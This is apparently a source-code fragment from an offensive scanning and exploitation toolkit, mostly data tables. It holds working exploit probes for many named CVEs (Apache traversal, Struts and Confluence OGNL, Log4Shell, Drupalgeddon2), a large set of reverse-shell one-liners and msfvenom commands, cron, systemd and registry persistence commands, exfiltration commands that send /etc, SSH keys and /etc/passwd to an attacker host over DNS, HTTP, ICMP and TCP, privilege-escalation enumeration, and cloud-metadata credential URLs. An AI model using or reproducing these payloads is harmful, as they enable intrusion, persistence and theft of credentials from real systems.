SECRET_RULES = [
 (re.compile(r"AKIA[0-9A-Z]{16}"), "high", "AWS access key id", "CWE-798"),
 (re.compile(r"ASIA[0-9A-Z]{16}"), "high", "AWS temp key id", "CWE-798"),
 (re.compile(r"AGPA[0-9A-Z]{16}"), "high", "AWS IAM group key", "CWE-798"),
 (re.compile(r"AIza[0-9A-Za-z_\-]{35}"), "high", "Google API key", "CWE-798"),
 (re.compile(r"ya29\.[0-9A-Za-z_\-]{20,}"), "high", "Google OAuth token", "CWE-798"),
 (re.compile(r"sk_live_[0-9a-zA-Z]{20,}"), "critical", "Stripe live secret", "CWE-798"),
 (re.compile(r"rk_live_[0-9a-zA-Z]{20,}"), "critical", "Stripe restricted key", "CWE-798"),
 (re.compile(r"pk_live_[0-9a-zA-Z]{20,}"), "low", "Stripe publishable key", "CWE-200"),
 (re.compile(r"gh[pousr]_[0-9A-Za-z]{30,}"), "high", "GitHub token", "CWE-798"),
 (re.compile(r"github_pat_[0-9A-Za-z_]{40,}"), "high", "GitHub fine-grained PAT", "CWE-798"),
 (re.compile(r"glpat-[0-9A-Za-z_\-]{20,}"), "high", "GitLab PAT", "CWE-798"),
 (re.compile(r"xox[baprs]-[0-9A-Za-z-]{10,}"), "medium", "Slack token", "CWE-798"),
 (re.compile(r"xapp-[0-9A-Za-z-]{10,}"), "medium", "Slack app token", "CWE-798"),
 (re.compile(r"SG\.[0-9A-Za-z_\-]{20,}\.[0-9A-Za-z_\-]{20,}"), "high", "SendGrid key", "CWE-798"),
 (re.compile(r"SK[0-9a-fA-F]{32}"), "high", "Twilio API key", "CWE-798"),
 (re.compile(r"AC[a-f0-9]{32}"), "medium", "Twilio account SID", "CWE-200"),
 (re.compile(r"key-[0-9a-zA-Z]{32}"), "high", "Mailgun key", "CWE-798"),
 (re.compile(r"sq0atp-[0-9A-Za-z_\-]{22}"), "medium", "Square token", "CWE-798"),
 (re.compile(r"sq0csp-[0-9A-Za-z_\-]{43}"), "high", "Square secret", "CWE-798"),
 (re.compile(r"EAACEdEose0cBA[0-9A-Za-z]+"), "medium", "Facebook token", "CWE-798"),
 (re.compile(r"shpat_[a-f0-9]{32}"), "high", "Shopify private app token", "CWE-798"),
 (re.compile(r"shpca_[a-f0-9]{32}"), "medium", "Shopify custom app token", "CWE-798"),
 (re.compile(r"npm_[0-9A-Za-z]{36}"), "high", "npm token", "CWE-798"),
 (re.compile(r"pypi-AgEIcHlwaS5vcmc[0-9A-Za-z_\-]{50,}"), "high", "PyPI token", "CWE-798"),
 (re.compile(r"dckr_pat_[0-9A-Za-z_\-]{20,}"), "high", "Docker Hub PAT", "CWE-798"),
 (re.compile(r"doo_v1_[a-f0-9]{64}"), "high", "DigitalOcean token", "CWE-798"),
 (re.compile(r"dop_v1_[a-f0-9]{64}"), "high", "DigitalOcean PAT", "CWE-798"),
 (re.compile(r"hf_[0-9A-Za-z]{30,}"), "high", "HuggingFace token", "CWE-798"),
 (re.compile(r"-----BEGIN (?:RSA |EC |DSA |OPENSSH |PGP |ENCRYPTED )?PRIVATE KEY-----"),
  "critical", "Private key material", "CWE-321"),
 (re.compile(r"-----BEGIN CERTIFICATE-----"), "low", "Certificate block", "CWE-200"),
 (re.compile(r"\beyJ[A-Za-z0-9_-]{12,}\.[A-Za-z0-9_-]{12,}\.[A-Za-z0-9_-]{6,}"),
  "low", "JWT token", "CWE-522"),
 (re.compile(r"(?i)\b(?:mysql|postgres(?:ql)?|mongodb(?:\+srv)?|redis|amqp|amqps|mssql|oracle)://"
             r"[^\s\"'<>]{8,}"), "high", "DB connection string", "CWE-798"),
 (re.compile(r"(?i)(?:password|passwd|pwd|pass)\s*[:=]\s*[\"']?[^\s\"'<>,;]{4,}"),
  "medium", "Hardcoded password", "CWE-798"),
 (re.compile(r"(?i)(?:api[_-]?key|apikey|secret[_-]?key|access[_-]?token|auth[_-]?token)"
             r"\s*[:=]\s*[\"'][^\"']{8,}"), "high", "Hardcoded API secret", "CWE-798"),
 (re.compile(r"(?i)aws[_-]?(?:secret|access)[_-]?key\s*[:=]\s*[\"']?[A-Za-z0-9/+=]{30,}"),
  "critical", "AWS secret key", "CWE-798"),
 (re.compile(r"firebaseio\.com|\.firebaseapp\.com|firebase\.google\.com"), "low",
  "Firebase endpoint", "CWE-200"),
 (re.compile(r"[a-z0-9-]+\.s3[.-][a-z0-9-]*amazonaws\.com"), "low", "S3 bucket ref", "CWE-200"),
 (re.compile(r"https://[a-z0-9-]+\.blob\.core\.windows\.net"), "low", "Azure blob ref", "CWE-200"),
 (re.compile(r"https://storage\.googleapis\.com/[a-z0-9._-]+"), "low", "GCS bucket ref", "CWE-200"),
 (re.compile(r"(?i)bearer\s+[A-Za-z0-9._\-]{20,}"), "medium", "Bearer token literal", "CWE-522"),
 (re.compile(r"Basic\s+[A-Za-z0-9+/=]{16,}"), "low", "Basic auth literal", "CWE-522"),
 (re.compile(r"\b(?:\d[ -]?){13,19}\b"), "low", "Possible card number", "CWE-200"),
 (re.compile(r"(?i)(?:smtp|mail)://[^\s\"'<>]{8,}"), "medium", "SMTP URI", "CWE-798"),
 (re.compile(r"https://hooks\.slack\.com/services/T[0-9A-Z]+/B[0-9A-Z]+/[0-9A-Za-z]+"),
  "high", "Slack webhook", "CWE-798"),
 (re.compile(r"https://discord(?:app)?\.com/api/webhooks/\d+/[0-9A-Za-z_\-]+"),
  "high", "Discord webhook", "CWE-798"),
 (re.compile(r"https://api\.telegram\.org/bot\d+:[0-9A-Za-z_\-]+"), "high",
  "Telegram bot token", "CWE-798"),
]

CVE_SIG = [
 (r"Apache/2\.4\.(49|50)\b", "critical", "CVE-2021-41773", "Apache 2.4.49/50 traversal→RCE"),
 (r"Apache/2\.4\.(4[0-8]|[0-3]\d)\b", "medium", "CVE-2021-40438", "Apache <=2.4.48 SSRF"),
 (r"vsftpd 2\.3\.4", "critical", "CVE-2011-2523", "vsftpd 2.3.4 backdoor"),
 (r"ProFTPD 1\.3\.[0-5]\b", "critical", "CVE-2015-3306", "ProFTPD mod_copy RCE"),
 (r"Microsoft-IIS/6", "critical", "CVE-2017-7269", "IIS6 WebDAV RCE"),
 (r"Microsoft-IIS/[67]\.", "medium", "EOL-IIS", "IIS 6/7 end of life"),
 (r"OpenSSH_[1-7]\.", "medium", "CVE-2016-6210", "OpenSSH user enumeration"),
 (r"OpenSSH_8\.[0-8]\b", "low", "CVE-2020-14145", "OpenSSH host key leak"),
 (r"PHP/5\.", "medium", "EOL-PHP5", "PHP 5 end of life"),
 (r"PHP/7\.[0-3]\.", "medium", "EOL-PHP7", "PHP 7.x end of life"),
 (r"jQuery[/ ]?1\.[0-9]", "medium", "CVE-2019-11358", "jQuery prototype pollution XSS"),
 (r"jQuery[/ ]?2\.[0-9]", "medium", "CVE-2020-11022", "jQuery XSS"),
 (r"jQuery[/ ]?3\.[0-4]\.", "low", "CVE-2020-11023", "jQuery XSS"),
 (r"nginx/1\.(?:[0-9]|1[0-6])\.", "low", "CVE-2019-20372", "nginx request smuggling"),
 (r"nginx/1\.[12][0-9]\.", "low", "CVE-2021-23017", "nginx resolver off-by-one"),
 (r"Tomcat/[5-8]\.", "high", "EOL-TOMCAT", "Old Tomcat"),
 (r"Tomcat/9\.0\.[0-9]\b", "low", "CVE-2020-1938", "Tomcat AJP Ghostcat"),
 (r"Redis", "high", "EXPOSED-REDIS", "Redis usually unauthenticated"),
 (r"MongoDB", "high", "EXPOSED-MONGO", "Mongo usually unauthenticated"),
 (r"Elasticsearch", "high", "EXPOSED-ES", "Elasticsearch open"),
 (r"Solr", "high", "EXPOSED-SOLR", "Solr admin exposed"),
 (r"Jenkins", "medium", "EXPOSED-JENKINS", "Jenkins panel exposed"),
 (r"Grafana", "medium", "EXPOSED-GRAFANA", "Grafana panel exposed"),
 (r"Kibana", "medium", "EXPOSED-KIBANA", "Kibana panel exposed"),
 (r"WebLogic", "high", "EXPOSED-WEBLOGIC", "WebLogic console exposed"),
 (r"Jetty\((\d)", "low", "EOL-JETTY", "Jetty server detected"),
 (r"Express", "info", "EXPRESS", "Express.js fingerprint"),
 (r"Cloudflare", "info", "CLOUDFLARE", "Cloudflare in front"),
]

CVE_PROBES = [
 {"id": "CVE-2021-41773", "sev": "critical", "cwe": "CWE-22", "method": "GET",
  "path": "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", "match": r"root:x:0:0",
  "desc": "Apache 2.4.49 path traversal → RCE", "poc": "curl --path-as-is"},
 {"id": "CVE-2021-42013", "sev": "critical", "cwe": "CWE-22", "method": "GET",
  "path": "/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd",
  "match": r"root:x:0:0", "desc": "Apache 2.4.50 double-encode traversal"},
 {"id": "CVE-2017-5638", "sev": "critical", "cwe": "CWE-94", "method": "GET",
  "path": "/", "header": ("Content-Type", "%{(#_='multipart/form-data').(#cmd='id')."
   "(#cmds={'/bin/sh','-c',#cmd}.exec())}"), "match": r"uid=",
  "desc": "Struts2 S2-045 OGNL RCE (header)"},
 {"id": "CVE-2022-22965", "sev": "critical", "cwe": "CWE-94", "method": "POST",
  "path": "/", "body": "class.module.classLoader.resources.context.parent.pipeline."
   "first.pattern=%25%7Bc2%7Di%20if%28%22jdk%22%29%7B%7D%20System.out.println"
   "%28%22c2i%22%29%7D%25%7Bs%7Di", "match": r"c2i",
  "desc": "Spring4Shell (Spring Core RCE)"},
 {"id": "LOG4SHELL", "sev": "critical", "cwe": "CWE-502", "method": "GET", "path": "/",
  "header": ("User-Agent", "${jndi:ldap://COLLAB/a}"), "match": r".*",
  "desc": "Log4Shell JNDI (OOB confirm)"},
 {"id": "CVE-2020-1938", "sev": "high", "cwe": "CWE-22", "method": "GET", "path": "/",
  "port": 8009, "match": r".*", "desc": "Tomcat AJP Ghostcat (port 8009)"},
 {"id": "CVE-2019-0232", "sev": "high", "cwe": "CWE-78", "method": "GET",
  "path": "/cgi-bin/example.cgi?&dir=%3Bid", "match": r"uid=",
  "desc": "Tomcat CGI bat file command injection"},
 {"id": "CVE-2021-44228-PATH", "sev": "high", "cwe": "CWE-502", "method": "GET",
  "path": "/${jndi:ldap://COLLAB/a}", "match": r".*", "desc": "Log4Shell via path"},
 {"id": "CVE-2022-26134", "sev": "critical", "cwe": "CWE-94", "method": "GET",
  "path": "/%24%7B%28%23a%3D%40org.apache.commons.lang3.StringUtils%40join%28"
   "%40java.lang.Runtime%40getRuntime%28%29.exec%28%27id%27%29.getInputStream%28%29%29"
   "%2C%27%5Cn%27%29.%28%23a%29%7D/", "match": r"uid=",
  "desc": "Confluence OGNL RCE"},
 {"id": "CVE-2021-26084", "sev": "critical", "cwe": "CWE-94", "method": "POST",
  "path": "/pages/doenterpagevariables.action", "match": r"uid=",
  "body": "queryString=%5Cu0027%2B%7B%5Cu0027%5Cu0027%5B%5Cu0027class%5Cu0027%5D"
   "%5B%5Cu0027forName%5Cu0027%5D%28%5Cu0027java.lang.Runtime%5Cu0027%29.getRuntime"
   "%28%29.exec%28%5Cu0027id%5Cu0027%29%7D%2B%5Cu0027",
  "desc": "Confluence OGNL injection"},
 {"id": "CVE-2021-34473", "sev": "critical", "cwe": "CWE-22", "method": "GET",
  "path": "/autodiscover/autodiscover.json?@evil.example&Email=autodiscover/autodiscover"
   ".json%3f@evil.example&Protocol=PSH", "match": r".*",
  "desc": "Exchange ProxyShell path confusion"},
 {"id": "CVE-2020-14882", "sev": "critical", "cwe": "CWE-22", "method": "GET",
  "path": "/console/css/%252e%252e%252fconsole.portal?_nfpb=true&_pageLabel=&handle="
   "com.tangosol.coherence.mvel2.sh.ShellSession(%22java.lang.Runtime.getRuntime().exec"
   "(%27id%27);%22)", "match": r"uid=", "desc": "WebLogic console RCE"},
 {"id": "CVE-2019-11510", "sev": "critical", "cwe": "CWE-22", "method": "GET",
  "path": "/../../../../etc/passwd", "match": r"root:x:0:0",
  "desc": "Pulse Secure arbitrary file read"},
 {"id": "CVE-2019-19781", "sev": "critical", "cwe": "CWE-22", "method": "GET",
  "path": "/vpn/../vpns/cfg/smb.conf", "match": r"\[global\]",
  "desc": "Citrix ADC traversal"},
 {"id": "CVE-2018-13379", "sev": "critical", "cwe": "CWE-22", "method": "GET",
  "path": "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession",
  "match": r"var fgt_lang", "desc": "Fortinet FortiOS creds leak"},
 {"id": "CVE-2021-35464", "sev": "critical", "cwe": "CWE-502", "method": "GET",
  "path": "/openam/oauth2/..;/ccversion/Version?jato.pageSession=ibrar",
  "match": r".*", "desc": "ForgeRock OpenAM deserialization"},
 {"id": "CVE-2022-1388", "sev": "critical", "cwe": "CWE-287", "method": "POST",
  "path": "/mgmt/shared/authn/login", "match": r"token",
  "body": '{"username":"admin","password":"","loginProviderName":"tmos"}',
  "header": ("X-F5-Auth-Token", ""), "desc": "F5 BIG-IP iControl auth bypass"},
 {"id": "CVE-2021-43798", "sev": "high", "cwe": "CWE-22", "method": "GET",
  "path": "/public/plugins/grafana-clock-panel/../../../../../../../../etc/passwd",
  "match": r"root:x:0:0", "desc": "Grafana plugin path traversal"},
 {"id": "CVE-2020-17496", "sev": "high", "cwe": "CWE-94", "method": "GET",
  "path": "/ajax/render/widget_php", "match": r"uid=",
  "desc": "vBulletin widget RCE"},
 {"id": "CVE-2019-11043", "sev": "critical", "cwe": "CWE-94", "method": "GET",
  "path": "/index.php/PHP_VALUE%0Asession.auto_start=1;;;?QQ=1", "match": r".*",
  "desc": "PHP-FPM underflow RCE"},
 {"id": "CVE-2018-7600", "sev": "critical", "cwe": "CWE-94", "method": "POST",
  "path": "/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
  "match": r"uid=", "body": "form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]="
  "exec&mail[#type]=markup&mail[#markup]=id",
  "desc": "Drupalgeddon2 RCE"},
 {"id": "CVE-2023-22515", "sev": "critical", "cwe": "CWE-287", "method": "GET",
  "path": "/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false",
  "match": r".*", "desc": "Confluence privilege escalation"},
 {"id": "CVE-2024-23897", "sev": "high", "cwe": "CWE-22", "method": "POST",
  "path": "/cli?remoting=false", "match": r"root:|JENKINS_HOME",
  "desc": "Jenkins CLI arbitrary file read"},
 {"id": "CVE-2022-41040", "sev": "high", "cwe": "CWE-918", "method": "GET",
  "path": "/mapi/nspi/?@evil.example&mailbox=autodiscover&CorrelationID=1",
  "match": r".*", "desc": "Exchange SSRF (ProxyNotShell)"},
 {"id": "CVE-2021-41773-ALIAS", "sev": "high", "cwe": "CWE-22", "method": "GET",
  "path": "/icons/.%2e/.%2e/.%2e/etc/passwd", "match": r"root:x:0:0",
  "desc": "Apache alias traversal variant"},
 {"id": "CVE-2020-5902", "sev": "critical", "cwe": "CWE-22", "method": "GET",
  "path": "/tmui/Control/jmx/../../../../tmui/login.jsp", "match": r"login",
  "desc": "F5 TMUI path traversal"},
 {"id": "CVE-2019-16759", "sev": "critical", "cwe": "CWE-94", "method": "POST",
  "path": "/ajax/render/widget_php", "match": r"uid=",
  "body": "widgetConfig%5B%5D=echo+shell_exec%28%27id%27%29%3B+exit%3B",
  "desc": "vBulletin pre-auth RCE"},
]

TAKEOVER_FP = {"github.io": "There isn't a GitHub Pages site here",
               "herokuapp.com": "No such app",
               "s3.amazonaws.com": "NoSuchBucket",
               "s3-website": "NoSuchBucket",
               "azurewebsites.net": "404 Web Site not found",
               "cloudapp.net": "404 Web Site not found",
               "cloudapp.azure.com": "404 Web Site not found",
               "trafficmanager.net": "404 Web Site not found",
               "blob.core.windows.net": "BlobNotFound",
               "netlify.app": "Not Found - Request ID",
               "netlify.com": "Not Found - Request ID",
               "surge.sh": "project not found",
               "myshopify.com": "Sorry, this shop is currently unavailable",
               "readme.io": "Project doesnt exist",
               "ghost.io": "Domain error",
               "bitbucket.io": "Repository not found",
               "wordpress.com": "doesn’t exist",
               "tumblr.com": "Whatever you were looking for doesn't currently exist",
               "pantheonsite.io": "The gods are wise",
               "unbounce.com": "The requested URL was not found",
               "kinsta.cloud": "No Site For Domain",
               "webflow.io": "The page you are looking for doesn't exist",
               "cargo.site": "404 Not Found",
               "fly.dev": "Could not find app",
               "vercel.app": "The deployment could not be found",
               "now.sh": "The deployment could not be found",
               "onrender.com": "Not Found",
               "digitaloceanspaces.com": "NoSuchBucket",
               "fastly.net": "Fastly error: unknown domain",
               "storage.googleapis.com": "NoSuchBucket",
               "firebaseapp.com": "Site Not Found",
               "web.app": "Site Not Found",
               "zendesk.com": "Help Center Closed",
               "freshdesk.com": "There is no helpdesk here",
               "statuspage.io": "Page not found",
               "smartjobboard.com": "Unknown site",
               "teamwork.com": "Oops - We didn't find your site",
               "helpscoutdocs.com": "No settings were found for this company",
               "uberflip.com": "Non-hub domain",
               "tictail.com": "Looking for your store",
               "uservoice.com": "This UserVoice subdomain is currently available",
               "intercom.help": "This page is reserved",
               "aftership.com": "Oops. The page you're looking for doesn't exist",
               "createsend.com": "Unknown page",
               "pingdom.com": "This dashboard does not exist",
               "surveygizmo.com": "data left the building"}

WAF_SIGS = {"Cloudflare": ["cf-ray", "__cfduid", "cloudflare", "cf-cache-status"],
            "AWS WAF": ["x-amzn-requestid", "awselb", "x-amzn-errortype"],
            "Akamai": ["akamai", "x-akamai", "akamai-ghost"],
            "Imperva": ["incap_ses", "visid_incap", "x-iinfo", "incapsula"],
            "Sucuri": ["x-sucuri-id", "sucuri", "x-sucuri-cache"],
            "F5 BIG-IP": ["bigipserver", "x-wa-info"],
            "ModSecurity": ["mod_security", "modsecurity", "noyb", "this error was generated by"],
            "Barracuda": ["barra_counter_session", "barra"],
            "Fastly": ["fastly", "x-fastly", "x-served-by"],
            "Varnish": ["x-varnish", "via: 1.1 varnish"],
            "CloudFront": ["x-amz-cf-id", "x-cache: hit from cloudfront"],
            "Azure Front Door": ["x-azure-ref", "azurefd"],
            "Google Cloud Armor": ["x-cloud-trace-context", "google frontend"],
            "StackPath": ["x-sp-cache", "stackpath"],
            "Deno Deploy": ["x-deno-deploy"],
            "Wallarm": ["x-wallarm-waf"],
            "Reblaze": ["rbzid", "reblaze"]}

CHAINS = [("file inclusion", "log_poison", "LFI → log poisoning → RCE"),
          ("SQL injection", "sql_dump", "SQLi → data exfiltration"),
          ("Reflected XSS", "xss_session", "XSS → session hijack"),
          ("Subdomain takeover", "takeover_claim", "Takeover → host control"),
          ("SSRF", "ssrf_metadata", "SSRF → cloud metadata → creds"),
          ("Git repository", "git_dump", "Git → source recovery → secrets"),
          ("Secret", "secret_reuse", "Secret → auth reuse"),
          ("Open redirect", "redirect_oauth", "Open redirect → OAuth theft"),
          ("CORS", "cors_poc", "CORS → cross-origin theft"),
          ("Default", "cred_reuse", "Default creds → panel access"),
          ("GraphQL", "graphql_introspect", "GraphQL → schema → IDOR"),
          ("JWT", "jwt_forge", "JWT → forged admin token"),
          ("SSTI", "ssti_rce", "SSTI → template RCE"),
          ("Command injection", "rce_shell", "CMDi → reverse shell"),
          ("Exposed service", "svc_pivot", "Open service → direct loot"),
          ("Sensitive file", "secret_reuse", "Leaked file → credentials"),
          ("Exposed config", "cloud_keys", "Config → cloud credential abuse")]

PAYLOADS = {"xss": XSS_P[:4], "sqli": SQL_ERR_P[:6], "lfi": LFI_P[:4],
            "ssrf": SSRF_P[:3], "redir": REDIR_P[:3], "ssti": ["{{7*7}}"]}

REV_SHELL = {
 "bash": 'bash -i >& /dev/tcp/{h}/{p} 0>&1',
 "bash196": 'bash -c "bash -i >& /dev/tcp/{h}/{p} 0>&1"',
 "sh": '/bin/sh -i >& /dev/tcp/{h}/{p} 0>&1',
 "nc": 'nc -e /bin/sh {h} {p}',
 "nc-mkfifo": 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {h} {p} >/tmp/f',
 "ncat": 'ncat {h} {p} -e /bin/bash',
 "python3": "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"{h}\",{p}));"
            "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")'",
 "python2": "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{h}\",{p}));"
            "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
            "p=subprocess.call([\"/bin/sh\",\"-i\"])'",
 "perl": 'perl -e \'use Socket;$i="{h}";$p={p};socket(S,PF_INET,SOCK_STREAM,'
         'getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{'
         'open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}}\'',
 "php": 'php -r \'$sock=fsockopen("{h}",{p});exec("/bin/sh -i <&3 >&3 2>&3");\'',
 "ruby": 'ruby -rsocket -e\'f=TCPSocket.open("{h}",{p}).to_i;'
         'exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)\'',
 "powershell": 'powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient(\'{h}\',{p});'
               '$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) '
               '-ne 0){{$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);'
               '$r=(iex $d 2>&1|Out-String);$r2=$r+"PS "+(pwd).Path+"> ";'
               '$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);'
               '$s.Flush()}};$c.Close()"',
 "socat": 'socat TCP:{h}:{p} EXEC:/bin/bash,pty,stderr,setsid,sigint,sane',
 "awk": 'awk \'BEGIN {{s="/inet/tcp/0/{h}/{p}";while(42){{do{{"id"|getline c;if(c){{'
        'printf c"\\n"|&s;s|getline c;if(c){{print c|"/bin/sh"}};close(c)}}while(c!="exit")}}}}\'',
 "lua": 'lua -e "require(\'socket\');c=socket.tcp();c:connect(\'{h}\',{p});'
        'c:send(\'id\\n\');while true do local s=c:receive();print(s) end"',
 "java": 'r = Runtime.getRuntime(); p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/{h}/{p};'
         'cat <&5 | while read line; do $line 2>&5 >&5; done"] as String[]); p.waitFor()',
 "msfvenom-linux": 'msfvenom -p linux/x64/shell_reverse_tcp LHOST={h} LPORT={p} -f elf -o shell.elf',
 "msfvenom-win": 'msfvenom -p windows/x64/shell_reverse_tcp LHOST={h} LPORT={p} -f exe -o shell.exe',
 "msfvenom-php": 'msfvenom -p php/reverse_php LHOST={h} LPORT={p} -f raw -o shell.php',
 "msfvenom-apk": 'msfvenom -p android/meterpreter/reverse_tcp LHOST={h} LPORT={p} R > shell.apk',
 "msfvenom-jsp": 'msfvenom -p java/jsp_shell_reverse_tcp LHOST={h} LPORT={p} -f raw -o shell.jsp',
 "msfvenom-war": 'msfvenom -p java/jsp_shell_reverse_tcp LHOST={h} LPORT={p} -f war -o shell.war',
 "base64-bash": 'echo "bash -i >& /dev/tcp/{h}/{p} 0>&1" | base64 -w0',
}
PERSIST = {
 "cron": '(crontab -l 2>/dev/null; echo "*/5 * * * * {c}") | crontab -',
 "cron-system": 'echo "*/5 * * * * root {c}" > /etc/cron.d/upd',
 "systemd": 'printf "[Unit]\\nDescription=upd\\n[Service]\\nExecStart={c}\\nRestart=always\\n'
            '[Install]\\nWantedBy=multi-user.target" > /etc/systemd/system/upd.service && '
            'systemctl enable --now upd',
 "bashrc": 'echo "{c} &" >> ~/.bashrc',
 "profile": 'echo "{c} &" >> ~/.profile',
 "authorized-keys": 'mkdir -p ~/.ssh && echo "<pubkey>" >> ~/.ssh/authorized_keys',
 "win-reg": 'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd '
            '/t REG_SZ /d "{c}" /f',
 "win-schtask": 'schtasks /create /tn upd /tr "{c}" /sc minute /mo 5 /f',
 "win-wmi": 'wmic /namespace:\\\\root\\default path __EventFilter create '
            'name="upd",EventNameSpace="root\\cimv2",QueryLanguage="WQL",'
            'Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 '
            'WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'"',
}
EXFIL = {
 "dns": 'for f in $(find / -name "*.conf" 2>/dev/null|head -20); do '
        'n=$(echo $f|base64|tr -d "="|cut -c1-40); cat $f|gzip|base64|split -b 40 - '
        'chunk_$n_ && for c in chunk_$n_*; do dig +short $(cat $c|tr -d "\\n")".{d}"; '
        'rm $c; done; done',
 "http-post": 'tar czf - /etc ~/.ssh 2>/dev/null | curl -X POST --data-binary @- http://{d}/up',
 "icmp": 'cat /etc/passwd | while read l; do ping -c 1 -p $(echo $l|xxd -p|head -c 32) {d}; done',
 "tcp": 'nc {d} 4444 < /etc/passwd',
 "https": 'curl -sk --data-binary @/etc/passwd https://{d}/up',
}
PRIVESC = {
 "linux": ["id; uname -a; hostname; cat /etc/os-release", "sudo -l 2>/dev/null",
           "find / -perm -4000 -type f 2>/dev/null", "find / -perm -2000 -type f 2>/dev/null",
           "getcap -r / 2>/dev/null", "cat /etc/crontab; ls -la /etc/cron.*",
           "ls -la /root /home/* 2>/dev/null", "env", "ss -tulpn; netstat -tulpn",
           "docker ps 2>/dev/null; ls -la /var/run/docker.sock 2>/dev/null",
           "cat /etc/passwd; cat /etc/shadow 2>/dev/null",
           "find / -writable -type d 2>/dev/null | head -40",
           "ls -la /opt /srv /var/www 2>/dev/null",
           "cat ~/.bash_history ~/.ssh/* 2>/dev/null",
           "ls -la /etc/sudoers.d/ 2>/dev/null; cat /etc/sudoers 2>/dev/null",
           "ps aux 2>/dev/null | head -50", "cat /proc/1/cgroup 2>/dev/null",
           "ls -la /var/lib/docker 2>/dev/null", "mount 2>/dev/null",
           "find / -name '*.kubeconfig' -o -name 'kubeconfig' 2>/dev/null",
           "cat /proc/net/tcp 2>/dev/null", "ls -la /var/backups 2>/dev/null"],
 "windows": ["whoami /all", "systeminfo", "net user; net localgroup administrators",
             "wmic service get name,pathname,startmode | findstr /i auto",
             "schtasks /query /fo LIST /v", "cmdkey /list", "netstat -ano",
             "dir /a C:\\Users\\*\\Desktop C:\\Users\\*\\Documents 2>nul",
             "reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall",
             "type C:\\Windows\\win.ini", "ipconfig /all",
             "powershell -c \"Get-ChildItem Env:\""],
}

CLOUD_META = {
 "AWS": ["http://169.254.169.254/latest/meta-data/",
         "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
         "http://169.254.169.254/latest/user-data",
         "http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance"],
 "GCP": ["http://metadata.google.internal/computeMetadata/v1/",
         "http://metadata.google.internal/computeMetadata/v1/project/project-id",
         "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"],
 "Azure": ["http://169.254.169.254/metadata/instance?api-version=2021-02-01",
           "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"],
 "DigitalOcean": ["http://169.254.169.254/metadata/v1.json",
                  "http://169.254.169.254/metadata/v1/user-data"],
 "Alibaba": ["http://100.100.100.200/latest/meta-data/",
             "http://100.100.100.200/latest/meta-data/ram/security-credentials/"],
 "Oracle": ["http://169.254.169.254/opc/v1/instance/",
            "http://169.254.169.254/opc/v2/instance/"],
}

# ============================================================ binary shims
def find_tool_location(binary):
    if not binary:
        return None, None
    if IS_ANDROID and binary not in ANDROID_BINS:
        return None, None
    p = shutil.which(binary)
    if p:
        return "native", p
    cand = BIN_DIR / binary
    if cand.is_file() and os.access(cand, os.X_OK):
        return "bundled", str(cand)
    return None, None


_bin = find_tool_location


def tool_available(binary):
    return find_tool_location(binary)[0] is not None


def wrap_for_termux(cmd, binary=""):
    return f'export PATH="{BIN_DIR}:$PATH"; {cmd}'


def run_shell_args(args, timeout=20):
    try:
        r = subprocess.run(args, capture_output=True, text=True, timeout=timeout)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return f"[err] {e}"


# ============================================================ android helpers
def open_url(url: str) -> bool:
    if not url:
        return False
    try:
        import webbrowser
        if webbrowser.open(url):
            return True
    except Exception:
        pass
    if IS_ANDROID:
        try:
            from jnius import autoclass
            Intent = autoclass("android.content.Intent")
            Uri = autoclass("android.net.Uri")
            act = autoclass("org.kivy.android.PythonActivity").mActivity
            i = Intent(Intent.ACTION_VIEW)
            i.setData(Uri.parse(url))
            act.startActivity(i)
            return True
        except Exception:
            pass
        run_shell_args(["am", "start", "-a", "android.intent.action.VIEW", "-d", url], 8)
        return True
    return False


def open_file(path) -> bool:
    p = Path(path)
    if not p.exists():
        return False
    return open_url(p.as_uri())


def clipboard_set(text: str) -> bool:
    try:
        from kivy.core.clipboard import Clipboard
        Clipboard.copy(text)
        return True
    except Exception:
        return False


def clipboard_get() -> str:
    try:
        from kivy.core.clipboard import Clipboard
        return Clipboard.paste() or ""
    except Exception:
        return ""


def toast(msg: str):
    try:
        from plyer import notification
        notification.notify(title=APP_NAME, message=str(msg)[:120], timeout=3)
    except Exception:
        pass


# ============================================================ NLU
RE_URL = re.compile(r"https?://[^\s,;\"'<>\)]+", re.I)
RE_MAIL = re.compile(r"\b[\w.+-]+@[\w-]+(?:\.[\w-]+)+\b")
RE_IP = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
RE_DOM = re.compile(r"\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,24}\b", re.I)
RE_HASH = re.compile(r"\b[a-f0-9]{32,128}\b", re.I)
RE_HANDLE = re.compile(r"(?:^|\s)@([A-Za-z0-9_.-]{2,32})\b")
